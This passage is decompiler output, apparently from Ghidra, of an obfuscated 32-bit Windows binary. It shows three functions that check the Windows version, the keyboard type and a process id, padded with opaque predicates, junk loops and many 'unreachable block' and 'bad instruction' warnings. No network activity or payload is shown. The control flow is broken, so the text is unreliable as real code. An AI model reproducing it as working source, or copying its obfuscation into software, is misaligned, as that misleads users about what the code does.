        uVar10 = local_b8 != (HANDLE)0xffffffff;
                    // WARNING: Bad instruction - Truncating control flow here
        if (local_b8 != (HANDLE)0xffffffff) {
          CloseHandle(local_b8);
          if (!(bool)uVar10) {
            uVar10 = true;
          }
          if (!(bool)uVar10) {
            pcVar2 = (code *)swi(0x20);
            (*pcVar2)();
          }
        }
      }
      else {
        CloseHandle(local_b8);
        if (!(bool)uVar10) {
          uVar10 = true;
        }
        if (!(bool)uVar10) {
          pcVar2 = (code *)swi(0x20);
          (*pcVar2)();
        }
      }
    }
  }
  if (!(bool)uVar10) {
    uVar10 = true;
  }
  DAT_0042d5f4 = 1;
  if (!(bool)uVar10) {
    pcVar2 = (code *)swi(0x20);
    (*pcVar2)();
  }
  if ((bool)uVar10) goto LAB_00423a2f_1;
  bVar9 = false;
  while (!bVar9) {
LAB_00423a2f_1:
    bVar9 = true;
  }
  if (bVar9) goto LAB_00423a57_1;
  bVar9 = false;
  while (!bVar9) {
LAB_00423a57_1:
    bVar9 = true;
  }
  uVar10 = false;
  if (DAT_0042d5f4 == 0) {
    bVar9 = false;
    while (!bVar9) {
      bVar9 = true;
    }
    local_b8 = (HANDLE)0xab;
                    // WARNING: Could not recover jumptable at 0x00423b07. Too many branches
                    // WARNING: Treating indirect jump as call
    if (bVar9) goto LAB_00423b22_1;
    uVar10 = false;
    while (!(bool)uVar10) {
LAB_00423b22_1:
      uVar10 = true;
    }
  }
  if (!(bool)uVar10) {
    uVar10 = true;
  }
  if (!(bool)uVar10) {
    pcVar2 = (code *)swi(0x20);
    (*pcVar2)();
  }
  local_98.dwOSVersionInfoSize = 0x94;
  if (!(bool)uVar10) {
    uVar10 = true;
  }
  if (!(bool)uVar10) {
    pcVar2 = (code *)swi(0x20);
    (*pcVar2)();
  }
  if ((bool)uVar10) goto LAB_00423b90_1;
  bVar9 = false;
  while (!bVar9) {
LAB_00423b90_1:
    bVar9 = true;
  }
  piVar6 = (int *)GetVersionExA(&local_98);
  bVar9 = false;
  if (piVar6 != (int *)0x0) {
    while (bVar11 = false, bVar9) {
      *piVar6 = *piVar6 + (int)piVar6;
      pbVar1 = (byte *)(extraout_EDX_01 + 1);
      bVar8 = (byte)((uint)extraout_EDX_01 >> 8);
      bVar9 = CARRY1(*pbVar1,bVar8);
      *pbVar1 = *pbVar1 + bVar8;
    }
    while (!bVar11) {
      bVar11 = true;
    }
    if (local_98.dwPlatformId != 1) {
      local_b8 = (HANDLE)0x5;
    }
  }
  *in_stack_00000004 = *in_stack_00000004 & (uint)local_b8;
  return (uint)(local_b8 != (HANDLE)0xffffffff);
}



// WARNING: Instruction at (ram,0x00424a1a) overlaps instruction at (ram,0x00424a19)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0042489f)
// WARNING: Removing unreachable block (ram,0x0042426f)
// WARNING: Removing unreachable block (ram,0x004242ea)
// WARNING: Removing unreachable block (ram,0x004242f2)
// WARNING: Removing unreachable block (ram,0x004244ce)
// WARNING: Removing unreachable block (ram,0x00424622)
// WARNING: Removing unreachable block (ram,0x004246bf)
// WARNING: Removing unreachable block (ram,0x0042427b)
// WARNING: Removing unreachable block (ram,0x00424276)
// WARNING: Removing unreachable block (ram,0x004242ad)
// WARNING: Removing unreachable block (ram,0x004242a8)
// WARNING: Removing unreachable block (ram,0x004241e1)
// WARNING: Removing unreachable block (ram,0x00424284)
// WARNING: Removing unreachable block (ram,0x0042459a)
// WARNING: Removing unreachable block (ram,0x00424ad8)
// WARNING: Removing unreachable block (ram,0x00424ab0)
// WARNING: Removing unreachable block (ram,0x00424a4c)
// WARNING: Removing unreachable block (ram,0x00424a54)
// WARNING: Removing unreachable block (ram,0x00424a21)
// WARNING: Removing unreachable block (ram,0x00424a1c)
// WARNING: Removing unreachable block (ram,0x00424982)
// WARNING: Removing unreachable block (ram,0x00424904)
// WARNING: Removing unreachable block (ram,0x004248d3)
// WARNING: Removing unreachable block (ram,0x00424897)
// WARNING: Removing unreachable block (ram,0x00424840)
// WARNING: Removing unreachable block (ram,0x00424818)
// WARNING: Removing unreachable block (ram,0x004247a6)
// WARNING: Removing unreachable block (ram,0x004246f5)
// WARNING: Removing unreachable block (ram,0x004246cd)
// WARNING: Removing unreachable block (ram,0x0042464a)
// WARNING: Removing unreachable block (ram,0x00424572)
// WARNING: Removing unreachable block (ram,0x004244f6)
// WARNING: Removing unreachable block (ram,0x00424422)
// WARNING: Removing unreachable block (ram,0x004243fa)
// WARNING: Removing unreachable block (ram,0x0042438c)
// WARNING: Removing unreachable block (ram,0x00424364)
// WARNING: Removing unreachable block (ram,0x00424317)
// WARNING: Removing unreachable block (ram,0x004241b9)
// WARNING: Removing unreachable block (ram,0x0042412d)
// WARNING: Removing unreachable block (ram,0x00424135)
// WARNING: Removing unreachable block (ram,0x00424105)
// WARNING: Removing unreachable block (ram,0x00424093)
// WARNING: Removing unreachable block (ram,0x0042406b)
// WARNING: Removing unreachable block (ram,0x00423fdf)
// WARNING: Removing unreachable block (ram,0x00423fb7)
// WARNING: Removing unreachable block (ram,0x00423f53)
// WARNING: Removing unreachable block (ram,0x00423f2b)
// WARNING: Removing unreachable block (ram,0x00423f61)
// WARNING: Removing unreachable block (ram,0x00423fc5)
// WARNING: Removing unreachable block (ram,0x00423fed)
// WARNING: Removing unreachable block (ram,0x00424079)
// WARNING: Removing unreachable block (ram,0x004240a1)
// WARNING: Removing unreachable block (ram,0x0042411f)
// WARNING: Removing unreachable block (ram,0x004241ab)
// WARNING: Removing unreachable block (ram,0x004241d3)
// WARNING: Removing unreachable block (ram,0x00424281)
// WARNING: Removing unreachable block (ram,0x004242b3)
// WARNING: Removing unreachable block (ram,0x0042431a)
// WARNING: Removing unreachable block (ram,0x0042437e)
// WARNING: Removing unreachable block (ram,0x00424414)
// WARNING: Removing unreachable block (ram,0x00424504)
// WARNING: Removing unreachable block (ram,0x0042458c)
// WARNING: Removing unreachable block (ram,0x00424630)
// WARNING: Removing unreachable block (ram,0x00424658)
// WARNING: Removing unreachable block (ram,0x004246e7)
// WARNING: Removing unreachable block (ram,0x0042478c)
// WARNING: Removing unreachable block (ram,0x004247b4)
// WARNING: Removing unreachable block (ram,0x00424832)
// WARNING: Removing unreachable block (ram,0x004248cf)
// WARNING: Removing unreachable block (ram,0x004248f6)
// WARNING: Removing unreachable block (ram,0x00424968)
// WARNING: Removing unreachable block (ram,0x004248dc)
// WARNING: Removing unreachable block (ram,0x00424a3e)
// WARNING: Removing unreachable block (ram,0x00424a3f)
// WARNING: Removing unreachable block (ram,0x00424aca)
// WARNING: Removing unreachable block (ram,0x004244dc)
// WARNING: Removing unreachable block (ram,0x004243ec)
// WARNING: Removing unreachable block (ram,0x00423f39)
// WARNING: Removing unreachable block (ram,0x0042495a)
// WARNING: Removing unreachable block (ram,0x0042477e)
// WARNING: Removing unreachable block (ram,0x004242b6)
// WARNING: Removing unreachable block (ram,0x004240f7)
// WARNING: Removing unreachable block (ram,0x00424208)
// WARNING: Removing unreachable block (ram,0x004248d9)
// WARNING: Removing unreachable block (ram,0x00424990)
// WARNING: Heritage AFTER dead removal. Example location: s0xffffff58 : 0x004246b1
// WARNING: Removing unreachable block (ram,0x0042492b)
// WARNING: Removing unreachable block (ram,0x004247db)
// WARNING: Removing unreachable block (ram,0x0042467f)
// WARNING: Removing unreachable block (ram,0x004240c8)
// WARNING: Removing unreachable block (ram,0x00423f88)
// WARNING: Removing unreachable block (ram,0x00424014)
// WARNING: Removing unreachable block (ram,0x0042452b)
// WARNING: Removing unreachable block (ram,0x0042471c)
// WARNING: Removing unreachable block (ram,0x00424867)
// WARNING: Removing unreachable block (ram,0x00424901)
// WARNING: Removing unreachable block (ram,0x00424aff)
// WARNING: Removing unreachable block (ram,0x00424953)
// WARNING: Removing unreachable block (ram,0x00424803)
// WARNING: Removing unreachable block (ram,0x0042474f)
// WARNING: Removing unreachable block (ram,0x004246a7)
// WARNING: Removing unreachable block (ram,0x00424553)
// WARNING: Removing unreachable block (ram,0x004240f0)
// WARNING: Removing unreachable block (ram,0x0042403c)
// WARNING: Removing unreachable block (ram,0x00423fb0)
// WARNING: Removing unreachable block (ram,0x00423fad)
// WARNING: Removing unreachable block (ram,0x00424039)
// WARNING: Removing unreachable block (ram,0x004240ed)
// WARNING: Removing unreachable block (ram,0x00424550)
// WARNING: Removing unreachable block (ram,0x004246a4)
// WARNING: Removing unreachable block (ram,0x0042474c)
// WARNING: Removing unreachable block (ram,0x00424800)
// WARNING: Removing unreachable block (ram,0x00424950)
// WARNING: Removing unreachable block (ram,0x004249b7)
// WARNING: Removing unreachable block (ram,0x00424569)
// WARNING: Removing unreachable block (ram,0x00424564)
// WARNING: Removing unreachable block (ram,0x0042480f)
// WARNING: Removing unreachable block (ram,0x0042480a)
// WARNING: Removing unreachable block (ram,0x004249dc)
// WARNING: Removing unreachable block (ram,0x00424783)
// WARNING: Removing unreachable block (ram,0x004240fc)
// WARNING: Removing unreachable block (ram,0x00424070)
// WARNING: Removing unreachable block (ram,0x00423fbc)
// WARNING: Removing unreachable block (ram,0x0042495f)
// WARNING: Removing unreachable block (ram,0x004249df)
// WARNING: Removing unreachable block (ram,0x00424a13)
// WARNING: Removing unreachable block (ram,0x00424a0e)
// WARNING: Removing unreachable block (ram,0x00423fc2)
// WARNING: Removing unreachable block (ram,0x00424076)
// WARNING: Removing unreachable block (ram,0x00424102)
// WARNING: Removing unreachable block (ram,0x0042456f)
// WARNING: Removing unreachable block (ram,0x00424789)
// WARNING: Removing unreachable block (ram,0x00424815)
// WARNING: Removing unreachable block (ram,0x00424965)
// WARNING: Removing unreachable block (ram,0x0042498d)
// WARNING: Removing unreachable block (ram,0x0042483d)
// WARNING: Removing unreachable block (ram,0x004247b1)
// WARNING: Removing unreachable block (ram,0x00424597)
// WARNING: Removing unreachable block (ram,0x00424154)
// WARNING: Removing unreachable block (ram,0x0042412a)
// WARNING: Removing unreachable block (ram,0x00423fea)
// WARNING: Removing unreachable block (ram,0x0042409e)
// WARNING: Removing unreachable block (ram,0x00424a19)
// WARNING: Removing unreachable block (ram,0x00424179)
// WARNING: Removing unreachable block (ram,0x0042417c)
// WARNING: Removing unreachable block (ram,0x004241b0)
// WARNING: Removing unreachable block (ram,0x004241b6)
// WARNING: Removing unreachable block (ram,0x004241de)
// WARNING: Restarted to delay deadcode elimination for space: stack

byte * __fastcall FUN_00423ef0(undefined4 param_1,undefined4 param_2)

{
  code *pcVar1;
  byte *pbVar2;
  undefined2 uVar3;
  undefined1 uVar4;
  bool bVar5;
  bool bVar6;
  uint *in_stack_00000004;
  undefined1 local_b0 [8];
  uint local_a8;
  int local_a4;
  undefined4 local_a0;
  _OSVERSIONINFOA local_9c;
  undefined4 local_8;
  
  if (&stack0xfffffffc < (undefined1 *)0xb0) goto LAB_00423f30_1;
  bVar5 = false;
  while (!bVar5) {
LAB_00423f30_1:
    bVar5 = true;
  }
  if (bVar5) goto LAB_00423f58_1;
  bVar5 = false;
  while (!bVar5) {
LAB_00423f58_1:
    bVar5 = true;
  }
  local_a8 = 0;
  local_8 = 0x53;
  local_a0 = 0x2445;
  _memset(local_b0,5,6);
  local_a8 = local_a8 + 0x400;
  local_9c.dwOSVersionInfoSize = 0x94;
                    // WARNING: Bad instruction - Truncating control flow here
  pbVar2 = (byte *)GetVersionExA(&local_9c);
  uVar4 = false;
  if ((pbVar2 != (byte *)0x0) && (uVar4 = local_9c.dwPlatformId == 0, local_9c.dwPlatformId != 1)) {
    bVar5 = false;
    if ((bool)uVar4) goto LAB_0042435b_1;
    while (bVar6 = false, bVar5) {
      bVar5 = (char)*pbVar2 < '\0';
      *pbVar2 = *pbVar2 << 1 | bVar5;
    }
    while (!bVar6) {
LAB_0042435b_1:
      bVar6 = true;
    }
    if (bVar6) goto LAB_00424383_1;
    pbVar2 = &DAT_90870972;
    uVar4 = false;
    while (!(bool)uVar4) {
LAB_00424383_1:
      uVar4 = true;
    }
    if (!(bool)uVar4) {
      pbVar2 = &DAT_90870972;
    }
    local_a8 = 0xff;
    if (!(bool)uVar4) {
      uVar4 = true;
    }
    if (!(bool)uVar4) {
      pcVar1 = (code *)swi(0x20);
      pbVar2 = (byte *)(*pcVar1)();
    }
    if (!(bool)uVar4) {
      uVar4 = true;
    }
    if (!(bool)uVar4) {
      pcVar1 = (code *)swi(0x20);
      pbVar2 = (byte *)(*pcVar1)();
    }
  }
  if ((bool)uVar4) goto LAB_004243f1_1;
  bVar5 = false;
  while (!bVar5) {
LAB_004243f1_1:
    bVar5 = true;
  }
  if (bVar5) goto LAB_00424419_1;
  pbVar2 = &DAT_90870972;
  uVar4 = false;
  while (!(bool)uVar4) {
LAB_00424419_1:
    uVar4 = true;
  }
  if (!(bool)uVar4) {
    pbVar2 = &DAT_90870972;
  }
  local_a4 = 1;
  if (!(bool)uVar4) {
    uVar4 = true;
  }
  if (!(bool)uVar4) {
    pcVar1 = (code *)swi(0x20);
    pbVar2 = (byte *)(*pcVar1)();
  }
  if (!(bool)uVar4) {
    uVar4 = true;
  }
  if (!(bool)uVar4) {
    pcVar1 = (code *)swi(0x20);
    pbVar2 = (byte *)(*pcVar1)();
  }
  if (ClientId.UniqueProcess == (void *)0x0) {
    local_a4 = 0;
  }
  uVar4 = false;
  if (local_a4 != 0) {
    while (!(bool)uVar4) {
      uVar4 = true;
    }
    if ((bool)uVar4) goto LAB_004244fb_1;
    pbVar2 = &DAT_90870972;
    bVar5 = false;
    while (!bVar5) {
LAB_004244fb_1:
      bVar5 = true;
    }
    if (!bVar5) {
      pbVar2 = &DAT_90870972;
    }
    uVar4 = true;
  }
  if (!(bool)uVar4) {
    uVar4 = true;
  }
  if (!(bool)uVar4) {
    pcVar1 = (code *)swi(0x20);
    pbVar2 = (byte *)(*pcVar1)();
  }
  if (!(bool)uVar4) {
    uVar4 = true;
  }
  if (!(bool)uVar4) {
    pcVar1 = (code *)swi(0x20);
    pbVar2 = (byte *)(*pcVar1)();
  }
  bVar5 = false;
  if (in_stack_00000004 != (uint *)0x0) {
    while (!bVar5) {
      bVar5 = true;
    }
    if (bVar5) goto LAB_0042464f_1;
    bVar5 = false;
    while (!bVar5) {
LAB_0042464f_1:
      bVar5 = true;
    }
    pbVar2 = (byte *)(local_a8 & 0x500);
    bVar5 = false;
                    // WARNING: Bad instruction - Truncating control flow here
    while (!bVar5) {
      bVar5 = true;
    }
    if (bVar5) goto LAB_004246ec_1;
    pbVar2 = &DAT_90870972;
    bVar5 = false;
    while (!bVar5) {
LAB_004246ec_1:
      bVar5 = true;
    }
    if (!bVar5) {
      pbVar2 = &DAT_90870972;
    }
    *in_stack_00000004 = local_a8;
  }
  if (local_a8 == 0x400) {
    pbVar2 = (byte *)((uint)pbVar2 & 0xffff0000);
  }
  else {
    if (local_a8 < 0x400) goto LAB_00424a43_1;
    uVar4 = false;
    while (!(bool)uVar4) {
LAB_00424a43_1:
      uVar4 = true;
    }
    if (!(bool)uVar4) {
      pbVar2 = &DAT_90870972;
      uVar4 = true;
    }
    if (!(bool)uVar4) {
      pcVar1 = (code *)swi(0x20);
      pbVar2 = (byte *)(*pcVar1)();
    }
    if (!(bool)uVar4) {
      uVar4 = true;
    }
    if (!(bool)uVar4) {
      pcVar1 = (code *)swi(0x20);
      pbVar2 = (byte *)(*pcVar1)();
    }
    bVar5 = false;
    if ((bool)uVar4) goto LAB_00424aa7_1;
    while (bVar6 = false, bVar5) {
      bVar5 = *(byte **)pbVar2 < pbVar2 || *(int *)pbVar2 - (int)pbVar2 == 0;
      *(int *)pbVar2 = (*(int *)pbVar2 - (int)pbVar2) + -1;
    }
    while (!bVar6) {
LAB_00424aa7_1:
      bVar6 = true;
    }
    if (bVar6) {
      uVar3 = (undefined2)((uint)pbVar2 >> 0x10);
      goto LAB_00424acf_1;
    }
    uVar3 = 36999;
    bVar5 = false;
    while (!bVar5) {
LAB_00424acf_1:
      bVar5 = true;
    }
    if (!bVar5) {
      uVar3 = 36999;
    }
    pbVar2 = (byte *)CONCAT22(uVar3,1);
  }
  return pbVar2;
}



// WARNING: Instruction at (ram,0x00425461) overlaps instruction at (ram,0x00425460)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0042548b)
// WARNING: Removing unreachable block (ram,0x0042540e)
// WARNING: Removing unreachable block (ram,0x00424b50)
// WARNING: Removing unreachable block (ram,0x004252b9)
// WARNING: Removing unreachable block (ram,0x00425416)
// WARNING: Removing unreachable block (ram,0x00425493)
// WARNING: Removing unreachable block (ram,0x004252c5)
// WARNING: Removing unreachable block (ram,0x004252c0)
// WARNING: Removing unreachable block (ram,0x00425422)
// WARNING: Removing unreachable block (ram,0x0042541d)
// WARNING: Removing unreachable block (ram,0x00425520)
// WARNING: Removing unreachable block (ram,0x004254ea)
// WARNING: Removing unreachable block (ram,0x004254b8)
// WARNING: Removing unreachable block (ram,0x00425455)
// WARNING: Removing unreachable block (ram,0x004253b3)
// WARNING: Removing unreachable block (ram,0x004252e8)
// WARNING: Removing unreachable block (ram,0x004252ce)
// WARNING: Removing unreachable block (ram,0x00425220)
// WARNING: Removing unreachable block (ram,0x0042518a)
// WARNING: Removing unreachable block (ram,0x00425162)
// WARNING: Removing unreachable block (ram,0x004250fe)
// WARNING: Removing unreachable block (ram,0x004250d6)
// WARNING: Removing unreachable block (ram,0x004250de)
// WARNING: Removing unreachable block (ram,0x004250ab)
// WARNING: Removing unreachable block (ram,0x00425028)
// WARNING: Removing unreachable block (ram,0x00425000)
// WARNING: Removing unreachable block (ram,0x00424f67)
// WARNING: Removing unreachable block (ram,0x00424f3f)
// WARNING: Removing unreachable block (ram,0x00424eb3)
// WARNING: Removing unreachable block (ram,0x00424e8b)
// WARNING: Removing unreachable block (ram,0x00424e27)
// WARNING: Removing unreachable block (ram,0x00424dff)
// WARNING: Removing unreachable block (ram,0x00424d59)
// WARNING: Removing unreachable block (ram,0x00424cf5)
// WARNING: Removing unreachable block (ram,0x00424ccd)
// WARNING: Removing unreachable block (ram,0x00424c41)
// WARNING: Removing unreachable block (ram,0x00424c19)
// WARNING: Removing unreachable block (ram,0x00424bb5)
// WARNING: Removing unreachable block (ram,0x00424b8a)
// WARNING: Removing unreachable block (ram,0x00424b7f)
// WARNING: Removing unreachable block (ram,0x00424b84)
// WARNING: Removing unreachable block (ram,0x00424b8d)
// WARNING: Removing unreachable block (ram,0x00424ba7)
// WARNING: Removing unreachable block (ram,0x00424c0b)
// WARNING: Removing unreachable block (ram,0x00424c33)
// WARNING: Removing unreachable block (ram,0x00424cbf)
// WARNING: Removing unreachable block (ram,0x00424ce7)
// WARNING: Removing unreachable block (ram,0x00424d4b)
// WARNING: Removing unreachable block (ram,0x00424d81)
// WARNING: Removing unreachable block (ram,0x00424e0d)
// WARNING: Removing unreachable block (ram,0x00424e35)
// WARNING: Removing unreachable block (ram,0x00424e99)
// WARNING: Removing unreachable block (ram,0x00424ec1)
// WARNING: Removing unreachable block (ram,0x00424f4d)
// WARNING: Removing unreachable block (ram,0x00424f75)
// WARNING: Removing unreachable block (ram,0x0042500e)
// WARNING: Removing unreachable block (ram,0x00425016)
// WARNING: Removing unreachable block (ram,0x00424fe3)
// WARNING: Removing unreachable block (ram,0x00425036)
// WARNING: Removing unreachable block (ram,0x004250f0)
// WARNING: Removing unreachable block (ram,0x00425154)
// WARNING: Removing unreachable block (ram,0x0042517c)
// WARNING: Removing unreachable block (ram,0x00425212)
// WARNING: Removing unreachable block (ram,0x0042525d)
// WARNING: Removing unreachable block (ram,0x004252cb)
// WARNING: Removing unreachable block (ram,0x004252f6)
// WARNING: Removing unreachable block (ram,0x00425399)
// WARNING: Removing unreachable block (ram,0x0042542b)
// WARNING: Removing unreachable block (ram,0x00425431)
// WARNING: Removing unreachable block (ram,0x00425463)
// WARNING: Removing unreachable block (ram,0x004253c1)
// WARNING: Removing unreachable block (ram,0x004254bb)
// WARNING: Removing unreachable block (ram,0x00425512)
// WARNING: Removing unreachable block (ram,0x004254f8)
// WARNING: Removing unreachable block (ram,0x00425428)
// WARNING: Removing unreachable block (ram,0x004253e8)
// WARNING: Removing unreachable block (ram,0x004250c8)
// WARNING: Removing unreachable block (ram,0x00424bac)
// WARNING: Removing unreachable block (ram,0x00424ff9)
// WARNING: Removing unreachable block (ram,0x004252ed)
// WARNING: Removing unreachable block (ram,0x004254ef)
// WARNING: Removing unreachable block (ram,0x004254f5)
// WARNING: Removing unreachable block (ram,0x004252f3)
// WARNING: Removing unreachable block (ram,0x00425125)
// WARNING: Removing unreachable block (ram,0x00425005)
// WARNING: Removing unreachable block (ram,0x00424ee8)
// WARNING: Removing unreachable block (ram,0x00424da8)
// WARNING: Removing unreachable block (ram,0x00424c68)
// WARNING: Removing unreachable block (ram,0x00424bb2)
// WARNING: Removing unreachable block (ram,0x00424bdc)
// WARNING: Removing unreachable block (ram,0x00424d1c)
// WARNING: Removing unreachable block (ram,0x00424e5c)
// WARNING: Removing unreachable block (ram,0x00424f9c)
// WARNING: Removing unreachable block (ram,0x0042505d)
// WARNING: Removing unreachable block (ram,0x004251b1)
// WARNING: Removing unreachable block (ram,0x00425284)
// WARNING: Removing unreachable block (ram,0x00425324)
// WARNING: Removing unreachable block (ram,0x00425327)
// WARNING: Removing unreachable block (ram,0x00425547)
// WARNING: Removing unreachable block (ram,0x0042556c)
// WARNING: Removing unreachable block (ram,0x0042534f)
// WARNING: Removing unreachable block (ram,0x0042534c)
// WARNING: Removing unreachable block (ram,0x004251d6)
// WARNING: Removing unreachable block (ram,0x0042514a)
// WARNING: Removing unreachable block (ram,0x00424f10)
// WARNING: Removing unreachable block (ram,0x00424f0d)
// WARNING: Removing unreachable block (ram,0x00424e81)
// WARNING: Removing unreachable block (ram,0x00424dcd)
// WARNING: Removing unreachable block (ram,0x00424d41)
// WARNING: Removing unreachable block (ram,0x00424c8d)
// WARNING: Removing unreachable block (ram,0x00424c01)
// WARNING: Removing unreachable block (ram,0x00424c04)
// WARNING: Removing unreachable block (ram,0x00424c90)
// WARNING: Removing unreachable block (ram,0x00424d44)
// WARNING: Removing unreachable block (ram,0x00424dd0)
// WARNING: Removing unreachable block (ram,0x00424e84)
// WARNING: Removing unreachable block (ram,0x0042500b)
// WARNING: Removing unreachable block (ram,0x0042514d)
// WARNING: Removing unreachable block (ram,0x004251d9)
// WARNING: Removing unreachable block (ram,0x0042551d)
// WARNING: Removing unreachable block (ram,0x0042556f)
// WARNING: Removing unreachable block (ram,0x00425159)
// WARNING: Removing unreachable block (ram,0x00424f44)
// WARNING: Removing unreachable block (ram,0x00424e90)
// WARNING: Removing unreachable block (ram,0x00424d50)
// WARNING: Removing unreachable block (ram,0x00424c10)
// WARNING: Removing unreachable block (ram,0x00424cc4)
// WARNING: Removing unreachable block (ram,0x00424e04)
// WARNING: Removing unreachable block (ram,0x00425033)
// WARNING: Removing unreachable block (ram,0x00425217)
// WARNING: Removing unreachable block (ram,0x00424d78)
// WARNING: Removing unreachable block (ram,0x00424d73)
// WARNING: Removing unreachable block (ram,0x0042515f)
// WARNING: Removing unreachable block (ram,0x00424f4a)
// WARNING: Removing unreachable block (ram,0x00424e96)
// WARNING: Removing unreachable block (ram,0x00424e0a)
// WARNING: Removing unreachable block (ram,0x00424d56)
// WARNING: Removing unreachable block (ram,0x00424c16)
// WARNING: Removing unreachable block (ram,0x00424cca)
// WARNING: Removing unreachable block (ram,0x0042521d)
// WARNING: Removing unreachable block (ram,0x00424f72)
// WARNING: Removing unreachable block (ram,0x00424ebe)
// WARNING: Removing unreachable block (ram,0x00424e32)
// WARNING: Removing unreachable block (ram,0x00424d7e)
// WARNING: Removing unreachable block (ram,0x00424cf2)
// WARNING: Removing unreachable block (ram,0x00424c3e)
// WARNING: Removing unreachable block (ram,0x00425187)

byte * __fastcall FUN_00424b30(uint param_1,undefined4 param_2)

{
  byte *pbVar1;
  code *pcVar2;
  uint uVar3;
  byte *pbVar4;
  int *piVar5;
  undefined2 uVar6;
  byte bVar7;
  int extraout_EDX;
  undefined1 *puVar8;
  undefined4 unaff_ESI;
  undefined1 uVar9;
  bool bVar10;
  bool bVar11;
  
  puVar8 = &stack0xfffffffc;
  uVar3 = FUN_00425583();
  if ((uVar3 & 0xffff) == 0) {
    pcVar2 = (code *)swi(0x68);
    uVar3 = (*pcVar2)(unaff_ESI,puVar8,&stack0xffffff54);
    uVar9 = uVar3 < 0x4300;
  }
  else {
    uVar9 = true;
  }
  if (!(bool)uVar9) {
    uVar9 = true;
  }
  if (!(bool)uVar9) {
    pcVar2 = (code *)swi(0x20);
    (*pcVar2)();
  }
  if ((bool)uVar9) goto LAB_004250cd_1;
  bVar10 = false;
  while (!bVar10) {
LAB_004250cd_1:
    bVar10 = true;
  }
  if (bVar10) goto LAB_004250f5_1;
  bVar10 = false;
  while (!bVar10) {
LAB_004250f5_1:
    bVar10 = true;
  }
  *(undefined4 *)(puVar8 + -0x94) = 0x94;
  pbVar4 = (byte *)GetVersionExA((LPOSVERSIONINFOA)(puVar8 + -0x94));
  bVar10 = false;
  if (pbVar4 != (byte *)0x0) {
    while (bVar11 = false, bVar10) {
      *(byte **)pbVar4 = pbVar4 + *(int *)pbVar4;
      pbVar1 = (byte *)(extraout_EDX + 1);
      bVar7 = (byte)((uint)extraout_EDX >> 8);
      bVar10 = CARRY1(*pbVar1,bVar7);
      *pbVar1 = *pbVar1 + bVar7;
    }
    while (!bVar11) {
      bVar11 = true;
    }
    if (!bVar11) {
      pbVar4 = &DAT_90870972;
    }
    if (*(int *)(puVar8 + -0x84) != 1) {
      *(undefined4 *)(puVar8 + -0x98) = 0xf;
    }
  }
  bVar10 = false;
  if (*(int *)(puVar8 + -0x98) == 0) {
    pbVar4 = (byte *)((uint)pbVar4 & 0xffff0000);
  }
  else {
    while (bVar11 = false, bVar10) {
      bVar7 = *pbVar4 + (byte)pbVar4;
      bVar10 = CARRY1(*pbVar4,(byte)pbVar4) || 0xfe < bVar7;
      *pbVar4 = bVar7 + 1;
    }
    while (!bVar11) {
      bVar11 = true;
    }
    if (bVar11) {
      uVar6 = (undefined2)((uint)pbVar4 >> 0x10);
      goto LAB_004253b8_1;
    }
    uVar6 = 36999;
    bVar10 = false;
    while (!bVar10) {
LAB_004253b8_1:
      bVar10 = true;
    }
    if (!bVar10) {
      uVar6 = 36999;
    }
    if (*(int *)(puVar8 + 8) != 0) {
      uVar3 = **(uint **)(puVar8 + 8);
      piVar5 = *(int **)(puVar8 + 8);
      *piVar5 = uVar3 + 0x34f;
      if (0xfffffcb0 < uVar3) goto LAB_0042545a_1;
      bVar10 = false;
      while (!bVar10) {
LAB_0042545a_1:
        bVar10 = true;
      }
      if (!bVar10) {
        piVar5 = (int *)&DAT_90870972;
      }
      uVar6 = (undefined2)((uint)piVar5 >> 0x10);
    }
    pbVar4 = (byte *)CONCAT22(uVar6,1);
  }
  return pbVar4;
}



uint FUN_00425583(void)

{
  uint uVar1;
  
  uVar1 = GetKeyboardType(0);
  if ((uVar1 == 7) &&
     ((((uVar1 = GetKeyboardType(1), uVar1 == 0xd01 || (uVar1 == 0xd02)) || (uVar1 == 0xd03)) ||
      (((uVar1 == 0xd04 || (uVar1 == 0xd05)) || ((uVar1 == 0xd06 || (uVar1 == 0xd07)))))))) {
    return CONCAT22((short)(uVar1 >> 0x10),1);
  }
  return uVar1 & 0xffff0000;
}


